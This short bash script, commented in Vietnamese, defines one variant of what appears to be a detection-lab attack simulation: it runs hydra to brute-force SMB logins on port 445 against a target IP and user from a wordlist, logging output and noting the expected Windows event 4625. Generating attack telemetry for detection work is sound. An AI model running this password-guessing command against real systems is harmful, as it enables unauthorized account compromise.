#!/usr/bin/env bash
# ĐƯỢC GỌI bởi run.sh. KHÔNG chạy trực tiếp.
run_smb_bruteforce() {
  log "Variant smb: bắt đầu brute force SMB (445) tới $TARGET_IP, user=$TARGET_USER"
  hydra -l "$TARGET_USER" -P "$(dirname "${BASH_SOURCE[0]}")/../wordlist.txt" \
        -t 4 -w 2 -f \
        smb://"$TARGET_IP" \
    | tee -a "${LAB_LOG_DIR}/bruteforce-smb.log"
  log "Xong biến thể smb. Mong đợi: Security 4625, có thể NTLM thay vì Kerberos tùy cấu hình."
}
